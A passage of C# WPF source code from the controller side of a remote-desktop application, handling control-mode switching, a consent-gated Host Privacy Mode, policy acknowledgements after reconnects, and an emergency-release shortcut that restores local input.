        var canAudio = frameReady && perms.HasFlag(DevicePermission.AudioAccess);

        if (_remoteControlActive && (!isConnected || !hasControlPermission))
        {
            _autoInputBlocked = true;
            _ = StopRemoteControlAsync(
                sendReleaseAll: true,
                hasControlPermission ? "Remote session disconnected" : "Remote control permission lost",
                silent: true);
        }

        var allowHideLocalCursor = ShouldHideLocalCursor(insideVideoArea: true);
        _remoteFloatingWindow?.SetSessionState(canControl, isConnected, allowHideLocalCursor);
        _remoteFullScreenWindow?.SetSessionState(canControl, isConnected, allowHideLocalCursor);
        _remoteFloatingWindow?.SetControlMode(_controlMode, _privacyScreenEnabled);
        _remoteFullScreenWindow?.SetControlMode(_controlMode, _privacyScreenEnabled);
        ToggleAudioButton.IsEnabled = canAudio;
        MainAudioIcon.IsOn = canAudio && _remoteAudioEnabled;
        ToggleAudioButton.ToolTip = _remoteAudioEnabled ? "Audio (on)" : "Audio (off)";
        ToggleAudioButton.Style = (Style)FindResource(_remoteAudioEnabled ? "PrimaryButtonStyle" : "SecondaryButtonStyle");
        ToggleMicrophoneButton.IsEnabled = canAudio;
        UpdateMicrophoneButton(_sessionClient.RemoteMicrophoneEnabled);
        var canCamera = frameReady && perms.HasFlag(DevicePermission.CameraAccess);
        ToggleCameraButton.IsEnabled = canCamera;
        UpdateCameraButtonState();
        var currentUnlockHost = _activeRemoteHost is { } activeUnlockHost
            ? (_adminVm.AllDevices.FirstOrDefault(d => d.Id == activeUnlockHost.Id) ?? activeUnlockHost)
            : null;
        UnlockRemoteHostButton.IsEnabled = _hostConfirmedLocked
            && currentUnlockHost is not null
            && currentUnlockHost.ConsentedPermissions.HasFlag(DevicePermission.RemoteUnlock);
        UpdateRemoteScreenConnectButton();
        UpdateActiveSessionIndicator();

        ControlModeComboBox.IsEnabled = canChangeMode;
        SharedControlModeItem.IsEnabled = canControlMode;
        ExclusiveControlModeItem.IsEnabled = canControlMode && !_loopbackSession;
        ExclusiveControlModeItem.Content = "Exclusive Control";
        ExclusiveControlModeItem.ToolTip = _loopbackSession
            ? "Exclusive Control: swallows physical input outside this Controller window while forwarding remote control."
            : "Suppress physical mouse and keyboard at the Host while you control it.";
        ViewOnlyControlModeItem.IsEnabled = canChangeMode;
        ViewOnlyControlModeItem.ToolTip = "View the Host screen without sending any mouse or keyboard input.";
        PrivacyScreenToggle.Content = "Privacy Mode";
        PrivacyScreenToggle.IsEnabled = canControlMode;
        PrivacyScreenToggle.ToolTip = _loopbackSession
            ? "Applies real Host Privacy Mode (press Ctrl+Shift+Alt+Esc anytime to restore display)."
            : "Hides the Host display while you keep seeing and controlling the live desktop.";
        SetPrivacySelection(_privacyScreenEnabled);
        PrivacyModeWatermark.Visibility = _privacyScreenEnabled ? Visibility.Visible : Visibility.Collapsed;
        UpdateHostConnectionButton(DevicesList?.SelectedItem as DeviceDto);
    }

    private void CancelControlPolicyWait()
    {
        CancellationTokenSource? cts;
        TaskCompletionSource<ControlPolicyStateDto>? pending;
        lock (_controlPolicySync)
        {
            cts = _controlPolicyWaitCts;
            _controlPolicyWaitCts = null;
            pending = _pendingControlPolicy;
            _pendingControlPolicy = null;
        }

        try { cts?.Cancel(); } catch { }
        try { cts?.Dispose(); } catch { }
        pending?.TrySetCanceled();
    }

    private async Task<ControlPolicyStateDto?> SendAndAwaitControlPolicyAsync(
        Guid sessionId,
        bool controlActive,
        ControlMode mode,
        bool privacyScreenEnabled,
        TimeSpan timeout)
    {
        var tcs = new TaskCompletionSource<ControlPolicyStateDto>(TaskCreationOptions.RunContinuationsAsynchronously);
        var waitCts = new CancellationTokenSource(timeout);
        var policySequence = _sessionClient.AllocateNextControlPolicySequence();
        CancellationTokenSource? previousCts;
        TaskCompletionSource<ControlPolicyStateDto>? previousPending;
        lock (_controlPolicySync)
        {
            previousCts = _controlPolicyWaitCts;
            previousPending = _pendingControlPolicy;
            _controlPolicyWaitCts = waitCts;
            _pendingControlPolicy = tcs;
            _pendingPolicySession = sessionId;
            _pendingPolicyMode = mode;
            _pendingPolicyPrivacy = privacyScreenEnabled;
            _pendingPolicyActive = controlActive;
            _pendingPolicySequence = policySequence;
        }

        try { previousCts?.Cancel(); } catch { }
        try { previousCts?.Dispose(); } catch { }
        previousPending?.TrySetCanceled();

        try
        {
            await _sessionClient.ReportRemoteControlStateAsync(
                sessionId,
                controlActive,
                _remoteAudioEnabled,
                mode,
                privacyScreenEnabled,
                emergencyShortcut: _shortcutMonitor?.CurrentShortcut,
                policySequence: policySequence);
            return await tcs.Task.WaitAsync(waitCts.Token);
        }
        catch (OperationCanceledException)
        {
            if ((controlActive && !privacyScreenEnabled && !_autoInputPointerInside) || _isClosing || _activeSessionId != sessionId)
                return null;

            SetActivityStatus("The Host did not confirm the control state in time. Input remains stopped or unchanged.");
            return null;
        }
        catch (TimeoutException)
        {
            SetActivityStatus("The Host did not confirm the control state in time. Input remains stopped or unchanged.");
            return null;
        }
        catch (Exception ex)
        {
            SetActivityStatus($"Control state report failed: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}");
            return null;
        }
        finally
        {
            lock (_controlPolicySync)
            {
                if (ReferenceEquals(_pendingControlPolicy, tcs))
                    _pendingControlPolicy = null;
                if (ReferenceEquals(_controlPolicyWaitCts, waitCts))
                    _controlPolicyWaitCts = null;
            }
            waitCts.Dispose();
        }
    }

    private void OnHubStateChanged(HubConnectionState state)
    {
        if (state == HubConnectionState.Connected)
            Interlocked.Exchange(ref _controlHeartbeatFailures, 0);
    }

    private async Task OnSessionChannelRejoinedAsync(Guid sessionId)
    {
        if (_activeSessionId != sessionId)
            return;

        _autoInputBlocked = false;
        Interlocked.Exchange(ref _controlHeartbeatFailures, 0);

        // Drop any wait that belonged to the pre-reconnect signalling channel.
        CancellationTokenSource? staleCts = null;
        lock (_controlPolicySync)
        {
            _pendingControlPolicy = null;
            staleCts = _controlPolicyWaitCts;
            _controlPolicyWaitCts = null;
        }
        try { staleCts?.Cancel(); } catch { }
        try { staleCts?.Dispose(); } catch { }

        if (_controlMode == ControlMode.ViewOnly)
            return;

        if (_remoteControlActive || _privacyScreenEnabled || _autoInputPointerInside)
            await ReconcileControlPolicyAfterReconnectAsync(sessionId);
    }

    private async Task ReconcileControlPolicyAfterReconnectAsync(Guid sessionId)
    {
        if (_activeSessionId != sessionId)
            return;

        _explicitPolicyTransitionInFlight = true;
        await _controlTransitionLock.WaitAsync();
        try
        {
            _controlModeChanging = true;
            try
            {
                var desiredActive = _remoteControlActive;
                var desiredMode = _controlMode == ControlMode.ViewOnly ? ControlMode.Shared : _controlMode;
                var desiredPrivacy = _privacyScreenEnabled;
                if (desiredMode == ControlMode.Shared && desiredPrivacy)
                    desiredPrivacy = false;

                var ack = await SendAndAwaitControlPolicyAsync(
                    sessionId,
                    desiredActive,
                    desiredMode,
                    desiredPrivacy,
                    TimeSpan.FromSeconds(5));

                if (ack is null)
                {
                    _remoteControlActive = false;
                    _autoInputBlocked = false;
                    _shortcutMonitor?.SetExclusiveMode(false);
                    SetControlModeSelection(_controlMode == ControlMode.ViewOnly ? ControlMode.ViewOnly : _controlMode);
                    UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                    SetActivityStatus("Control channel resynchronised; move the pointer or click to re-acquire input.");
                    return;
                }

                _remoteControlActive = ack.ControlActive;
                _controlMode = ack.Mode == ControlMode.Exclusive && ack.ExclusiveEnforced
                    ? ControlMode.Exclusive
                    : ControlMode.Shared;
                _privacyScreenEnabled = ack.PrivacyScreenActive;
                _autoInputBlocked = false;
                SetControlModeSelection(_controlMode);
                SetPrivacySelection(_privacyScreenEnabled);
                _shortcutMonitor?.SetExclusiveMode(_controlMode == ControlMode.Exclusive);
                if (_remoteControlActive || _privacyScreenEnabled)
                    StartInputHeartbeat();
                else
                    StopInputHeartbeat();
                FocusActiveRemoteSurface();
                UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
            }
            finally
            {
                _controlModeChanging = false;
            }
        }
        finally
        {
            _explicitPolicyTransitionInFlight = false;
            _controlTransitionLock.Release();
        }
    }

    private void OnControlPolicyStateReceived(ControlPolicyStateDto policy)
    {
        if (_activeSessionId is not Guid activeId || policy.SessionId != activeId)
            return;

        TaskCompletionSource<ControlPolicyStateDto>? matched = null;
        lock (_controlPolicySync)
        {
            if (_pendingControlPolicy is not null)
            {
                // A Host echoes the Controller's monotonically increasing PolicySequence.
                // Resolve on the sequence even when the Host rejected the requested fields,
                // so a rejected Privacy/Exclusive request cannot time out for 5-6 seconds.
                var sequenceMatches = policy.PolicySequence is long seq
                    && seq == _pendingPolicySequence;
                var legacyMatches = policy.PolicySequence is null
                    && policy.SessionId == _pendingPolicySession
                    && policy.ControlActive == _pendingPolicyActive
                    && policy.Mode == _pendingPolicyMode
                    && policy.PrivacyScreenActive == _pendingPolicyPrivacy;
                if (sequenceMatches || legacyMatches)
                {
                    matched = _pendingControlPolicy;
                    _pendingControlPolicy = null;
                }
                else
                {
                    // Any other ack while a transition is pending is stale/heartbeat noise.
                    return;
                }
            }

            if (matched is null
                && _controlModeChanging
                && policy.PolicySequence is long staleSeq
                && staleSeq < _pendingPolicySequence)
            {
                return;
            }
        }

        if (policy.SessionId == _activeSessionId)
        {
            // The Host acknowledgement is authoritative for Privacy Mode state. Even if
            // a duplicate/stale acknowledgement did not satisfy the pending request, keep the
            // visible switch aligned with what the Host actually reports.
            _privacyScreenEnabled = policy.PrivacyScreenActive;
            SetPrivacySelection(_privacyScreenEnabled);
        }

        if (matched is not null)
        {
            matched.TrySetResult(policy);
            return;
        }

        // The Host watchdog or the Host-side emergency shortcut released control without a new
        // Controller command. Reflect the authoritative Host state immediately and force Shared
        // mode so hovering over the viewport never snaps back into Exclusive Control.
        if (!policy.ControlActive)
        {
            _shortcutMonitor?.SetExclusiveMode(false);
            // View Only intentionally keeps the Host at Shared/controlActive=false. Do not
            // overwrite the user's View Only selection on every policy heartbeat.
            if (_controlMode != ControlMode.ViewOnly
                && (_controlMode != ControlMode.Shared || _preferredControlMode != ControlMode.Shared))
            {
                _controlMode = ControlMode.Shared;
                _preferredControlMode = ControlMode.Shared;
                SetControlModeSelection(ControlMode.Shared);
            }
            if (_remoteControlActive)
            {
                _autoInputBlocked = true;
                _ = StopRemoteControlAsync(
                    sendReleaseAll: false,
                    policy.Error ?? "Host released physical input.",
                    silent: true);
            }
            if (!string.IsNullOrWhiteSpace(policy.Error))
                SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(policy.Error));
            UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
        }

        // Unsolicited acknowledgement from a heartbeat or from the Host watchdog.
        if (policy.ControlActive && (_controlMode == ControlMode.Exclusive || policy.Mode == ControlMode.Exclusive) && !policy.ExclusiveEnforced)
        {
            _controlMode = ControlMode.Shared;
            _preferredControlMode = ControlMode.Shared;
            SetControlModeSelection(ControlMode.Shared);
            _shortcutMonitor?.SetExclusiveMode(false);
            UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
            SetActivityStatus("Host reported that Exclusive Control is no longer enforced. Shared Control retained.");
        }

        if (_privacyScreenEnabled && !policy.PrivacyScreenActive)
        {
            _privacyScreenEnabled = false;
            SetPrivacySelection(false);
            UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
            SetActivityStatus(policy.Error is { Length: > 0 } privacyError
                ? $"Host Privacy Mode ended: {AuditSecretRedactor.Sanitize(privacyError)}"
                : "Host Privacy Mode ended. The physical display was restored.");
        }
    }

    private void ControlModeComboBox_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_suppressControlModeUi)
            return;

        var selected = ReadSelectedControlMode();
        if (selected == _controlMode)
            return;

        if (_activeSessionId is not null)
        {
            // Keep UI displaying the confirmed mode until the Host confirms the transition.
            SetControlModeSelection(_controlMode);
            _ = SwitchControlModeAsync(selected);
            Dispatcher.BeginInvoke(new Action(FocusActiveRemoteSurface), DispatcherPriority.Input);
            return;
        }

        _controlMode = selected;
        _autoInputBlocked = selected == ControlMode.ViewOnly;
        _shortcutMonitor?.SetExclusiveMode(selected == ControlMode.Exclusive);
        SavePreferredControlMode(selected);
        UpdateSessionControlButtons(isConnected: false, _sessionClient.ActiveSessionPermissions);
    }



    private void ControlModeComboBox_DropDownClosed(object sender, EventArgs e)
    {
        if (_activeSessionId is not null)
            FocusActiveRemoteSurface();
    }

    private void PrivacyScreenToggle_Changed(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => PrivacyScreenToggle_ChangedCoreAsync(sender, e), "PrivacyScreenToggle_Changed");

    private async Task PrivacyScreenToggle_ChangedCoreAsync(object sender, RoutedEventArgs e)
    {
        if (_suppressControlModeUi)
            return;

        var requested = PrivacyScreenToggle.IsChecked == true;
        if (requested)
        {
            // Persist the intent, but do not mutate the live mode before ApplyPrivacyAsync
            // snapshots the true previous state. ApplyPrivacyAsync owns the transition.
            _preferredControlMode = ControlMode.Exclusive;
            SavePreferredControlMode(ControlMode.Exclusive);
            if (_activeSessionId is null)
            {
                _controlMode = ControlMode.Exclusive;
                SetControlModeSelection(ControlMode.Exclusive);
            }
        }

        if (_activeSessionId is null)
        {
            SavePreferredPrivacyScreen(requested);
            SetPrivacySelection(requested);
            SetActivityStatus(requested
                ? "Privacy Mode will activate with Exclusive Control after the connection is established."
                : "Privacy Mode disabled for the next connection.");
            return;
        }

        await ApplyPrivacyAsync(requested);
    }

    private async Task ApplyPrivacyAsync(bool requested)
    {
        if (_activeSessionId is not Guid sid)
        {
            if (requested)
            {
                _controlMode = ControlMode.Exclusive;
                _preferredControlMode = ControlMode.Exclusive;
                SavePreferredControlMode(ControlMode.Exclusive);
                SetControlModeSelection(ControlMode.Exclusive);
            }
            _privacyScreenEnabled = requested;
            SavePreferredPrivacyScreen(requested);
            SetPrivacySelection(requested);
            return;
        }

        _explicitPolicyTransitionInFlight = true;
        await _controlTransitionLock.WaitAsync();
        try
        {
        _controlModeChanging = true;
        try
        {
            var previousMode = _controlMode;
            var activeControl = _remoteControlActive;
            var mode = activeControl ? _controlMode : ControlMode.Shared;
            var requestControlActive = activeControl;
            if (requested)
            {
                // Privacy Mode is never allowed to run in Shared Control. Ask the Host
                // for Exclusive and privacy in one atomic policy update so there is no
                // interval where the physical display is hidden while input is shared.
                mode = ControlMode.Exclusive;
                requestControlActive = true;
            }
            else if (previousMode == ControlMode.Exclusive)
            {
                // Turning Privacy OFF while still in Exclusive must preserve Exclusive
                // control even if _remoteControlActive transiently dropped while the
                // toolbar was clicked or the viewport lost focus.
                mode = ControlMode.Exclusive;
                requestControlActive = true;
            }
            var previousPrivacy = _privacyScreenEnabled;
            // Optimistically reflect the requested state so the visible switch tracks the
            // action immediately; a negative Host acknowledgement below reverts it.
            _privacyScreenEnabled = requested;
            SetPrivacySelection(requested);
            var ack = await SendAndAwaitControlPolicyAsync(sid, controlActive: requestControlActive, mode, requested, TimeSpan.FromSeconds(6));
            if (ack is null || (requestControlActive && (!ack.ControlActive || (mode == ControlMode.Exclusive && !ack.ExclusiveEnforced))))
            {
                _privacyScreenEnabled = previousPrivacy;
                _controlMode = previousMode;
                SetControlModeSelection(previousMode);
                SetPrivacySelection(previousPrivacy);
                UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                SetActivityStatus(ack?.Error is { Length: > 0 } error
                    ? $"Privacy Mode failed: {AuditSecretRedactor.Sanitize(error)}"
                    : "Privacy Mode failed: the Host did not confirm Exclusive Control.");
                return;
            }

            _controlMode = ack.Mode == ControlMode.Exclusive && ack.ExclusiveEnforced
                ? ControlMode.Exclusive
                : ControlMode.Shared;
            _remoteControlActive = ack.ControlActive;
            _autoInputBlocked = false;
            SetControlModeSelection(_controlMode);
            _shortcutMonitor?.SetExclusiveMode(_controlMode == ControlMode.Exclusive);
            FocusActiveRemoteSurface();

            if (requested && !ack.PrivacyScreenActive)
            {
                _privacyScreenEnabled = previousPrivacy;
                _controlMode = previousMode;
                SetControlModeSelection(previousMode);
                SetPrivacySelection(previousPrivacy);
                UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                SetActivityStatus(ack.Error is { Length: > 0 } privacyError
                    ? $"Privacy Mode unsupported: {AuditSecretRedactor.Sanitize(privacyError)}"
                    : "Privacy Mode is unsupported on this Host. The physical display was not hidden.");
                return;
            }

            _privacyScreenEnabled = ack.PrivacyScreenActive;
            SetPrivacySelection(_privacyScreenEnabled);
            SavePreferredPrivacyScreen(_privacyScreenEnabled);
            if (_privacyScreenEnabled || _remoteControlActive)
                StartInputHeartbeat();
            else
                StopInputHeartbeat();
            UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
            SetActivityStatus(_privacyScreenEnabled ? "Host Privacy Mode active." : "Host Privacy Mode disabled.");
        }
        finally
        {
            _controlModeChanging = false;
            _explicitPolicyTransitionInFlight = false;
            if (_activeSessionId is not null)
                UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
        }
        }
        finally
        {
            _controlTransitionLock.Release();
        }
    }

    /// <summary>
    /// Runs directly on a ThreadPool thread (never blocked on WPF UI thread) when the user presses
    /// Alt+X, the configured shortcut, or Ctrl+Alt+Shift+Esc while Exclusive Control is active.
    /// The local Windows EmergencyReleaseSignal has ALREADY been pulsed by RemoteShortcutMonitor.
    /// </summary>
    private void HandleEmergencyReleaseOffUi(string reason)
    {
        Interlocked.Increment(ref _controlStateEpoch);
        CancelControlPolicyWait();
        var sid = _activeSessionId;
        var audioEnabled = _remoteAudioEnabled;
        var shortcut = _shortcutMonitor?.CurrentShortcut;

        // Immediately release local control state even if the UI thread is busy or frozen.
        _remoteControlActive = false;
        _controlMode = ControlMode.Shared;
        _preferredControlMode = ControlMode.Shared;
        _privacyScreenEnabled = false;
        _autoInputBlocked = true;

        if (_loopbackSession)
            EmergencyReleaseSignal.Trigger();

        if (sid is Guid activeSessionId && activeSessionId != Guid.Empty)
        {
            _ = Task.Run(async () =>
            {
                try
                {
                    await _sessionClient.SendRemoteInputAsync(new RemoteInputEventDto(
                        activeSessionId,
                        0,
                        RemoteInputEventKind.ReleaseAll,
                        SentAtUtc: DateTimeOffset.UtcNow));
                }
                catch
                {
                }

                try
                {
                    await _sessionClient.ReportRemoteControlStateAsync(
                        activeSessionId,
                        controlActive: false,
                        audioEnabled,
                        ControlMode.Shared,
                        privacyScreenEnabled: false,
                        emergencyShortcut: shortcut);
                }
                catch
                {
                }
            });
        }

        BeginUi(() =>
        {
            _controlMode = ControlMode.Shared;
            _preferredControlMode = ControlMode.Shared;
            _privacyScreenEnabled = false;
            _remoteControlActive = false;
            _autoInputBlocked = true;
            _shortcutMonitor?.SetExclusiveMode(false);
            StopInputHeartbeat();
            ReleaseViewportMouseCapture();
            SetControlModeSelection(ControlMode.Shared);
            SetPrivacySelection(false);
            SavePreferredControlMode(ControlMode.Shared);
            UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);
            UpdateControllerCursorFromCurrentPointer();
            SyncDetachedOverlayCursorPolicy();
            SetActivityStatus($"Emergency release: local mouse and keyboard restored (Shared Control). {AuditSecretRedactor.Sanitize(reason)}");
        });
    }

    private async Task SwitchControlModeAsync(ControlMode newMode)
    {
        if (_activeSessionId is not Guid sid)
            return;

        if (newMode == ControlMode.ViewOnly)
        {
            // View Only is wholly Controller-side: stop and release input, then tell the
            // Host that no control lease is held. The Host therefore returns to Shared.
            _controlMode = ControlMode.ViewOnly;
            _preferredControlMode = ControlMode.ViewOnly;
            SavePreferredControlMode(ControlMode.ViewOnly);
            _autoInputBlocked = true;
            _shortcutMonitor?.SetExclusiveMode(false);
            SetControlModeSelection(ControlMode.ViewOnly);
            if (_remoteControlActive)
            {
                await StopRemoteControlAsync(
                    sendReleaseAll: true,
                    "View Only selected",
                    silent: true,
                    releasePrivacy: true);
            }
            _privacyScreenEnabled = false;
            SetPrivacySelection(false);
            try
            {
                await _sessionClient.ReportRemoteControlStateAsync(
                    sid,
                    controlActive: false,
                    _remoteAudioEnabled,
                    ControlMode.Shared,
                    privacyScreenEnabled: false,
                    emergencyShortcut: _shortcutMonitor?.CurrentShortcut);
            }
            catch
            {
                // The local View Only state remains authoritative for input suppression.
            }
            UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
            SetActivityStatus("View Only enabled. Mouse and keyboard input are disabled for this session.");
            UpdateControllerCursorFromCurrentPointer();
            SyncDetachedOverlayCursorPolicy();
            return;
        }

        if (_controlMode == ControlMode.ViewOnly)
        {
            // Leaving View Only starts from release-all; the normal transition below
            // requests Shared or Exclusive and reacquires the Host input lease.
            _autoInputBlocked = false;
            _shortcutMonitor?.SetExclusiveMode(newMode == ControlMode.Exclusive);
        }

        if (newMode == ControlMode.Shared)
        {
            // Release Exclusive local safeguards immediately before waiting on any lock or network round-trip.
            _shortcutMonitor?.SetExclusiveMode(false);
            if (_loopbackSession)
                EmergencyReleaseSignal.Trigger();
        }

        _explicitPolicyTransitionInFlight = true;
        await _controlTransitionLock.WaitAsync();
        try
        {
        var previous = _controlMode;
        var previousPrivacy = _privacyScreenEnabled;
        _controlModeChanging = true;
        try
        {
            try
            {
                await _sessionClient.SendRemoteInputAsync(new RemoteInputEventDto(
                    sid,
                    0,
                    RemoteInputEventKind.ReleaseAll,
                    SentAtUtc: DateTimeOffset.UtcNow));
            }
            catch
            {
                // Mode change still proceeds; the Host releases held input when the policy changes.
            }

            var privacy = newMode == ControlMode.Exclusive && previousPrivacy;
            var requestControlActive = newMode == ControlMode.Exclusive || _remoteControlActive;
            var ack = await SendAndAwaitControlPolicyAsync(
                sid,
                controlActive: requestControlActive,
                newMode,
                privacy,
                TimeSpan.FromSeconds(5));

            if (newMode == ControlMode.Shared)
            {
                var confirmedShared = ack is not null
                    && ack.Mode == ControlMode.Shared
                    && !ack.ExclusiveEnforced;

                if (confirmedShared)
                {
                    _controlMode = ControlMode.Shared;
                    _privacyScreenEnabled = privacy && ack!.PrivacyScreenActive;
                    _remoteControlActive = ack!.ControlActive;
                    _autoInputBlocked = false;
                    _shortcutMonitor?.SetExclusiveMode(false);
                    SetControlModeSelection(ControlMode.Shared);
                    SetPrivacySelection(_privacyScreenEnabled);
                    FocusActiveRemoteSurface();
                    SavePreferredControlMode(ControlMode.Shared);
                    if (_remoteControlActive || _privacyScreenEnabled)
                        StartInputHeartbeat();
                    else
                        StopInputHeartbeat();
                    UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                    SetActivityStatus("Shared Control enabled. Normal local input restored.");
                    UpdateControllerCursorFromCurrentPointer();
                    SyncDetachedOverlayCursorPolicy();
                    return;
                }

                // NEVER revert back to Exclusive or re-send Exclusive when releasing to Shared fails!
                // Cut remote control and stop renewing the Host lease so the fail-safe lease guarantees release.
                _remoteControlActive = false;
                _autoInputBlocked = true;
                _shortcutMonitor?.SetExclusiveMode(false);
                StopInputHeartbeat();
                try
                {
                    await _sessionClient.ReportRemoteControlStateAsync(
                        sid,
                        controlActive: false,
                        _remoteAudioEnabled,
                        ControlMode.Shared,
                        privacyScreenEnabled: false,
                        emergencyShortcut: _shortcutMonitor?.CurrentShortcut);
                }
                catch
                {
                }

                if (_loopbackSession)
                {
                    // Local Windows EmergencyReleaseSignal already restored local input in loopback.
                    EmergencyReleaseSignal.Trigger();
                    _controlMode = ControlMode.Shared;
                    SetControlModeSelection(ControlMode.Shared);
                    SavePreferredControlMode(ControlMode.Shared);
                    UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                    SetActivityStatus("Local emergency release restored Shared Control (Host signalling did not acknowledge in time).");
                }
                else
                {
                    // The Host did not confirm Shared. Stop renewing the lease and leave
                    // the Controller in a clean Shared/no-control state instead of
                    // Exclusive + inactive + permanently blocked input.
                    _controlMode = ControlMode.Shared;
                    _preferredControlMode = ControlMode.Shared;
                    _remoteControlActive = false;
                    _autoInputBlocked = false;
                    SetControlModeSelection(ControlMode.Shared);
                    SavePreferredControlMode(ControlMode.Shared);
                    FocusActiveRemoteSurface();
                    UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                    SetActivityStatus(ack?.Error is { Length: > 0 } error
                        ? $"Host did not confirm Shared Control ({AuditSecretRedactor.Sanitize(error)}). Control stopped so Host fail-safe lease restores local input."
                        : "Host did not confirm Shared Control in time. Control stopped so Host fail-safe lease restores local input.");
                }
                return;
            }

            // Switching TO Exclusive Control requires explicit Host confirmation of ExclusiveEnforced.
            if (ack is null || !ack.ControlActive || ack.Mode != ControlMode.Exclusive || !ack.ExclusiveEnforced)
            {
                _controlMode = ControlMode.Shared;
                _privacyScreenEnabled = previousPrivacy;
                _shortcutMonitor?.SetExclusiveMode(false);
                SetControlModeSelection(ControlMode.Shared);
                SetPrivacySelection(previousPrivacy);
                UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                try
                {
                    await _sessionClient.ReportRemoteControlStateAsync(
                        sid,
                        controlActive: _remoteControlActive,
                        _remoteAudioEnabled,
                        ControlMode.Shared,
                        previousPrivacy,
                        emergencyShortcut: _shortcutMonitor?.CurrentShortcut);
                }
                catch
                {
                    // Best effort safe Shared state sync.
                }

                SetActivityStatus(ack?.Error is { Length: > 0 } error
                    ? $"Could not enable Exclusive Control: {AuditSecretRedactor.Sanitize(error)}. Shared Control retained."
                    : "Could not enable Exclusive Control: the Host did not confirm enforcement. Shared Control retained.");
                return;
            }

            _controlMode = ControlMode.Exclusive;
            _remoteControlActive = true;
            _privacyScreenEnabled = privacy && ack.PrivacyScreenActive;
            _autoInputBlocked = false;
            SetControlModeSelection(ControlMode.Exclusive);
            SetPrivacySelection(_privacyScreenEnabled);
            SavePreferredControlMode(ControlMode.Exclusive);
            FocusActiveRemoteSurface();
            StartInputHeartbeat();
            _shortcutMonitor?.SetEnabled(true);
            _shortcutMonitor?.SetExclusiveMode(true);
            UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
            SetActivityStatus($"Exclusive Control enabled (press {_shortcutMonitor?.CurrentShortcut ?? ControlShortcutParser.DefaultControlShortcut} anytime to release immediately).");
            UpdateControllerCursorFromCurrentPointer();
            SyncDetachedOverlayCursorPolicy();
            if (privacy && !_privacyScreenEnabled)
                SetActivityStatus($"Exclusive Control active, but Privacy Mode failed: {ack.Error ?? "unsupported on this Host"}");
        }
        finally
        {
            _controlModeChanging = false;
            if (_activeSessionId is not null)
                UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
        }
        }
        finally
        {
            _explicitPolicyTransitionInFlight = false;
            _controlTransitionLock.Release();
        }
    }

    private async Task ToggleControlModeAsync(bool fromShortcut)
    {
        if (_activeSessionId is null)
        {
            SetActivityStatus("Connect to a Host before changing the control mode.");
            return;
        }

        var next = _controlMode == ControlMode.Exclusive ? ControlMode.Shared : ControlMode.Exclusive;
        await SwitchControlModeAsync(next);
        if (fromShortcut && _controlMode == next)
        {
            SetActivityStatus(next == ControlMode.Exclusive
                ? $"Exclusive Control confirmed (press {_shortcutMonitor?.CurrentShortcut ?? ControlShortcutParser.DefaultControlShortcut} anytime to release)."
                : "Shared Control confirmed.");
        }
    }

    private ControlMode ReadSelectedControlMode()
    {
        var tag = (ControlModeComboBox.SelectedItem as ComboBoxItem)?.Tag as string;
        return tag switch
        {
            "Exclusive" => ControlMode.Exclusive,
            "ViewOnly" => ControlMode.ViewOnly,
            _ => ControlMode.Shared
        };
    }

    private void SetControlModeSelection(ControlMode mode)
    {
        var index = mode switch
        {
            ControlMode.Exclusive => 1,
            ControlMode.ViewOnly => 2,
            _ => 0
        };
        if (ControlModeComboBox.SelectedIndex == index)
            return;

        _suppressControlModeUi = true;
        try
        {
            ControlModeComboBox.SelectedIndex = index;
        }
        finally
        {
            _suppressControlModeUi = false;
        }
    }

    private void SetHostLockedUi(bool locked, string? detail = null)
    {
        if (HostLockedOverlay is null)
            return;
        _hostConfirmedLocked = locked;
        HostLockedOverlay.Visibility = locked ? Visibility.Visible : Visibility.Collapsed;
        var unlockHost = _activeRemoteHost is { } activeHost
            ? (_adminVm.AllDevices.FirstOrDefault(d => d.Id == activeHost.Id) ?? activeHost)
            : null;
        UnlockRemoteHostButton.IsEnabled = locked
            && unlockHost is not null
            && unlockHost.ConsentedPermissions.HasFlag(DevicePermission.RemoteUnlock);
        if (locked)
        {
            HostLockedOverlayDetail.Text = "Use Unlock to sign in";
            ConnectionStatusHeadlineText.Text = "Locked";
            ConnectionStatusDetailText.Text = string.IsNullOrWhiteSpace(detail)
                ? "Use Unlock to sign in."
                : UserFriendlyErrorMapper.ToFriendlyMessage(detail);
        }
        else if (string.Equals(ConnectionStatusHeadlineText.Text, "Locked", StringComparison.OrdinalIgnoreCase))
        {
            ConnectionStatusHeadlineText.Text = _activeSessionId is not null ? "Connected" : "Offline";
            ConnectionStatusDetailText.Text = string.Empty;
        }
    }

    private void SetPrivacySelection(bool selected)
    {
        if (PrivacyModeWatermark is not null)
            PrivacyModeWatermark.Visibility = selected ? Visibility.Visible : Visibility.Collapsed;

        // Privacy Mode can only run in Exclusive Control; keep the visible permission
        // dropdown aligned whenever privacy is shown as active.
        if (selected)
            SetControlModeSelection(ControlMode.Exclusive);

        // Privacy Mode blanks the captured Host cursor, so switch between the local pointer
        // (visible during privacy) and the captured Host pointer immediately on every toggle.
        UpdateControllerCursorFromCurrentPointer();
        SyncDetachedOverlayCursorPolicy();

        if (PrivacyScreenToggle.IsChecked == selected)
            return;

        _suppressControlModeUi = true;
        try
        {
            PrivacyScreenToggle.IsChecked = selected;
        }
        finally
        {
            _suppressControlModeUi = false;
        }
    }

